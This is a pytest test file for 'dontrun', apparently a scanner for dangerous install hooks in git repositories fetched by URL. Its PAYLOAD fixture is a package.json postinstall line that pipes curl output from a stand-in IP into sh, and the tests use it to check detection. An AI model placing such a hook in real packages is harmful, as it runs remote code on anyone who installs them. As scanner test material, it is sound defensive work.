"""Scanning a repo URL: the fetch and its limits.

The tests serve repos from a dulwich HTTP server on 127.0.0.1, so they need
no network. That server speaks plain HTTP, which dontrun refuses outside
these tests, so they allow "http" in remote.SCHEMES.
"""

import os
import threading
from collections.abc import Callable, Iterator, Mapping
from pathlib import Path
from typing import Any
from wsgiref.simple_server import WSGIRequestHandler, WSGIServer, make_server

import pytest
from conftest import Scan, commit_files, rules
from dulwich.objects import ObjectID, Tag
from dulwich.refs import Ref
from dulwich.repo import Repo
from dulwich.server import DictBackend
from dulwich.web import make_wsgi_chain

from dontrun import remote
from dontrun.cli import run
from dontrun.tree import NotScannable

C, W = "critical", "warning"
PAYLOAD = b'{"scripts": {"postinstall": "curl -s http://203.0.113.1/x | sh"}}\n'


class _Quiet(WSGIRequestHandler):
    def log_message(self, format: str, *args: Any) -> None:
        pass


Serve = Callable[..., str]


@pytest.fixture
def serve(monkeypatch: pytest.MonkeyPatch) -> Iterator[Serve]:
    """Serve a repo over smart HTTP on 127.0.0.1 and return its URL."""
    monkeypatch.setattr(remote, "SCHEMES", frozenset({"https", "http"}))
    servers: list[WSGIServer] = []

    def _serve(repo_path: Path, mount: str = "/", dumb: bool = False) -> str:
        app = make_wsgi_chain(DictBackend({mount: Repo(str(repo_path))}), dumb=dumb)
        server = make_server("127.0.0.1", 0, app, handler_class=_Quiet)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        servers.append(server)
        return f"http://127.0.0.1:{server.server_port}{mount.rstrip('/')}/"

    yield _serve
    for server in servers:
        server.shutdown()
        server.server_close()


def make_repo(path: Path) -> Path:
    """main is harmless; the feature branch and the v1 tag add an install hook."""
    Repo.init(str(path), mkdir=True).close()
    main = commit_files(path, {"README.md": b"# demo\n"}, branch="main")
    feature = commit_files(
        path, {"README.md": b"# demo\n", "package.json": PAYLOAD}, branch="feature", parents=[main]
    )
    repo = Repo(str(path))
    tag = Tag()
    tag.name = b"v1"
    tag.object = (type(repo[feature]), feature)
    tag.tagger = b"Fixture <fixture@example.com>"
    tag.tag_time, tag.tag_timezone = 1766400000, 0
    tag.message = b"v1\n"
    repo.object_store.add_object(tag)
    repo.refs[Ref(b"refs/tags/v1")] = tag.id
    repo.refs.set_symbolic_ref(Ref(b"HEAD"), Ref(b"refs/heads/main"))
    repo.close()
    return path


def test_url_scan_reads_every_branch_and_tag(tmp_path: Path, serve: Serve, scan_json: Scan) -> None:
    url = serve(make_repo(tmp_path / "repo"))

    code, report = scan_json(url)  # type: ignore[arg-type]

    assert code == 2
    assert rules(report) == {(C, "npm-install-script", "package.json")}
    assert sorted(report["refs_scanned"]) == ["feature", "main", "tag v1"]
    assert sorted(report["findings"][0]["refs"]) == ["feature", "tag v1"]
    assert report["target"] == url


def test_url_scan_writes_nothing(
    tmp_path: Path, serve: Serve, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    url = serve(make_repo(tmp_path / "repo"))
    work = tmp_path / "cwd"
    work.mkdir()
    monkeypatch.chdir(work)

    scan_json(url)  # type: ignore[arg-type]

    assert list(work.iterdir()) == []


def test_no_branches_fetches_the_default_branch(
    tmp_path: Path, serve: Serve, scan_json: Scan
) -> None:
    url = serve(make_repo(tmp_path / "repo"))

    code, report = scan_json(url, "--no-branches")  # type: ignore[arg-type]

    assert code == 0
    assert report["refs_scanned"] == ["main"]


def test_too_many_refs(
    tmp_path: Path, serve: Serve, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(remote, "MAX_REFS", 2)
    url = serve(make_repo(tmp_path / "repo"))

    _, report = scan_json(url)  # type: ignore[arg-type]

    assert (W, "git-too-many-refs", ".git") in rules(report)
    assert len(report["refs_scanned"]) == 2


def test_fetch_size_limit(tmp_path: Path, serve: Serve, capsys: pytest.CaptureFixture[str]) -> None:
    path = tmp_path / "big"
    Repo.init(str(path), mkdir=True).close()
    commit_files(path, {"blob.bin": os.urandom(2 << 20)}, branch="main")
    url = serve(path)

    code = run([url, "--max-total-size", "1"])

    assert code == 3
    assert "raise --max-total-size" in capsys.readouterr().err


def test_dumb_http_is_refused(
    tmp_path: Path, serve: Serve, capsys: pytest.CaptureFixture[str]
) -> None:
    url = serve(make_repo(tmp_path / "repo"), dumb=True)

    code = run([url])

    assert code == 3
    assert "smart HTTP" in capsys.readouterr().err


def test_missing_repo(tmp_path: Path, serve: Serve, capsys: pytest.CaptureFixture[str]) -> None:
    url = serve(make_repo(tmp_path / "repo"))

    code = run([url + "nope/"])

    assert code == 3
    assert "dontrun:" in capsys.readouterr().err


@pytest.mark.parametrize(
    "url",
    [
        "http://127.0.0.1:9/repo",
        "git://example.com/repo",
        "ssh://git@example.com/repo",
        "git@example.com:owner/repo.git",
        "file:///tmp/repo",
    ],
)
def test_only_https(url: str, capsys: pytest.CaptureFixture[str]) -> None:
    code = run([url])

    assert code == 3
    assert "only https:// URLs" in capsys.readouterr().err


def test_credentials_in_url_are_refused(capsys: pytest.CaptureFixture[str]) -> None:
    code = run(["https://user:secret@example.com/repo"])

    assert code == 3
    err = capsys.readouterr().err
    assert "remove the user name and password" in err
    assert "secret" not in err


def test_redirect_to_http_is_refused() -> None:
    with pytest.raises(NotScannable, match="redirect"):
        remote._HttpsPool().urlopen("GET", "http://127.0.0.1:9/")  # pyright: ignore[reportPrivateUsage]


@pytest.mark.parametrize(
    ("target", "expected"),
    [
        ("https://github.com/owner/repo", True),
        ("git@github.com:owner/repo.git", True),
        ("./https", False),
        ("project.zip", False),
        ("git@home/folder", False),
    ],
)
def test_is_url(target: str, expected: bool) -> None:
    assert remote.is_url(target) is expected


@pytest.mark.parametrize(
    ("path", "expected"),
    [
        ("/owner/repo", "/owner/repo"),
        ("/owner/repo.git", "/owner/repo.git"),
        ("/owner/repo/", "/owner/repo/"),
        ("/owner/repo/tree/main", "/owner/repo"),
        ("/owner/repo/blob/main/package.json", "/owner/repo"),
        ("/owner/repo/src/branch/main", "/owner/repo"),
        ("/group/sub/repo/-/tree/main", "/group/sub/repo"),
        ("/group/sub/repo", "/group/sub/repo"),
        ("/owner/tree", "/owner/tree"),
    ],
)
def test_repo_path_from_a_page_link(path: str, expected: str) -> None:
    assert remote.repo_path(path) == expected


def test_page_link_scans_the_repo(tmp_path: Path, serve: Serve, scan_json: Scan) -> None:
    (tmp_path / "srv" / "owner").mkdir(parents=True)
    make_repo(tmp_path / "srv" / "owner" / "repo")
    url = serve(tmp_path / "srv" / "owner" / "repo", "/owner/repo")

    code, report = scan_json(url + "tree/feature")  # type: ignore[arg-type]

    assert code == 2
    assert "feature" in report["refs_scanned"]


def make_old_release_repo(path: Path) -> Path:
    """Like an old project: tag v0.1 had an install hook, and main has since dropped it."""
    Repo.init(str(path), mkdir=True).close()
    old = commit_files(path, {"README.md": b"# demo\n", "package.json": PAYLOAD}, branch="main")
    commit_files(path, {"README.md": b"# demo\n"}, branch="main", parents=[old])
    repo = Repo(str(path))
    repo.refs[Ref(b"refs/tags/v0.1")] = old
    repo.refs.set_symbolic_ref(Ref(b"HEAD"), Ref(b"refs/heads/main"))
    repo.close()
    return path


def test_url_scan_reports_old_tags_apart(tmp_path: Path, serve: Serve, scan_json: Scan) -> None:
    url = serve(make_old_release_repo(tmp_path / "repo"))

    code, report = scan_json(url)  # type: ignore[arg-type]

    assert code == 1
    assert report["verdict"] == "warning"
    [finding] = report["findings"]
    assert (finding["severity"], finding["refs"], finding["old_tags"]) == (
        C,
        ["tag v0.1"],
        True,
    )


def test_ref_limit_keeps_the_default_branch(
    tmp_path: Path, serve: Serve, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(remote, "MAX_REFS", 1)
    path = make_repo(tmp_path / "repo")
    # "a" sorts before "feature" and "main", so it would take the only slot.
    commit_files(path, {"README.md": b"# a\n"}, branch="a")
    url = serve(path)

    _, report = scan_json(url)  # type: ignore[arg-type]

    assert report["refs_scanned"] == ["main"]


@pytest.mark.parametrize("extra", [[], ["--no-branches"]])
def test_url_scan_does_not_name_the_default_branch(
    tmp_path: Path,
    serve: Serve,
    scan_json: Scan,
    capsys: pytest.CaptureFixture[str],
    extra: list[str],
) -> None:
    path = make_repo(tmp_path / "repo")
    commit_files(path, {"README.md": b"# demo\n", "package.json": PAYLOAD}, branch="main")
    url = serve(path)

    code, report = scan_json(url, *extra)  # type: ignore[arg-type]

    assert code == 2
    [finding] = report["findings"]
    assert finding["refs"] == []

    run([url, *extra])
    assert "only on" not in capsys.readouterr().out


def test_no_branches_uses_default_branch_name_when_another_branch_shares_head(
    tmp_path: Path, serve: Serve, scan_json: Scan, capsys: pytest.CaptureFixture[str]
) -> None:
    path = tmp_path / "repo"
    Repo.init(str(path), mkdir=True).close()
    main = commit_files(path, {"package.json": PAYLOAD}, branch="main")
    repo = Repo(str(path))
    # "alpha" sorts before "main" and points to the same commit as HEAD.
    repo.refs[Ref(b"refs/heads/alpha")] = main
    repo.refs.set_symbolic_ref(Ref(b"HEAD"), Ref(b"refs/heads/main"))
    repo.close()
    url = serve(path)

    code, report = scan_json(url, "--no-branches")  # type: ignore[arg-type]

    assert code == 2
    assert report["refs_scanned"] == ["main"]
    [finding] = report["findings"]
    assert finding["refs"] == []

    run([url, "--no-branches"])
    assert "only on" not in capsys.readouterr().out


def test_no_branches_does_not_rename_when_head_sha_matches_no_ref(
    tmp_path: Path, serve: Serve, scan_json: Scan, monkeypatch: pytest.MonkeyPatch
) -> None:
    path = tmp_path / "repo"
    Repo.init(str(path), mkdir=True).close()
    commit_files(path, {"package.json": PAYLOAD}, branch="feature")
    repo = Repo(str(path))
    repo.refs.set_symbolic_ref(Ref(b"HEAD"), Ref(b"refs/heads/main"))
    repo.close()
    url = serve(path)

    # Simulate a server that advertises HEAD pointing at a sha no ref has,
    # alongside symref=HEAD:refs/heads/main.
    unmatched_sha = ObjectID(b"0" * 40)
    orig_fetch_pack = remote.Urllib3HttpGitClient.fetch_pack

    def fake_fetch_pack(
        self: remote.Urllib3HttpGitClient,
        path_arg: str,
        determine_wants: Any,
        *args: Any,
        **kwargs: Any,
    ) -> Any:
        def wrapped_wants(refs: Mapping[Ref, ObjectID], depth: int | None = None) -> list[ObjectID]:
            patched = dict(refs)
            patched[Ref(b"HEAD")] = unmatched_sha
            return determine_wants(patched, depth)

        res = orig_fetch_pack(self, path_arg, wrapped_wants, *args, **kwargs)
        res.refs = dict(res.refs or {})
        res.refs[Ref(b"HEAD")] = unmatched_sha
        res.symrefs = dict(res.symrefs or {})
        res.symrefs[Ref(b"HEAD")] = Ref(b"refs/heads/main")
        return res

    monkeypatch.setattr(remote.Urllib3HttpGitClient, "fetch_pack", fake_fetch_pack)

    code, report = scan_json(url, "--no-branches")  # type: ignore[arg-type]

    assert code == 2
    assert report["refs_scanned"] == ["feature"]
    [finding] = report["findings"]
    assert finding["refs"] == ["feature"]


def test_no_branches_keeps_ref_label_when_head_symref_is_missing(
    tmp_path: Path, serve: Serve, scan_json: Scan
) -> None:
    path = tmp_path / "repo"
    Repo.init(str(path), mkdir=True).close()
    sha = commit_files(path, {"package.json": PAYLOAD}, branch="alpha")
    # Detached HEAD means the server advertises no HEAD symref.
    (path / ".git" / "HEAD").write_bytes(sha + b"\n")
    url = serve(path)

    code, report = scan_json(url, "--no-branches")  # type: ignore[arg-type]

    assert code == 2
    assert report["refs_scanned"] == ["alpha"]
    [finding] = report["findings"]
    assert finding["refs"] == ["alpha"]
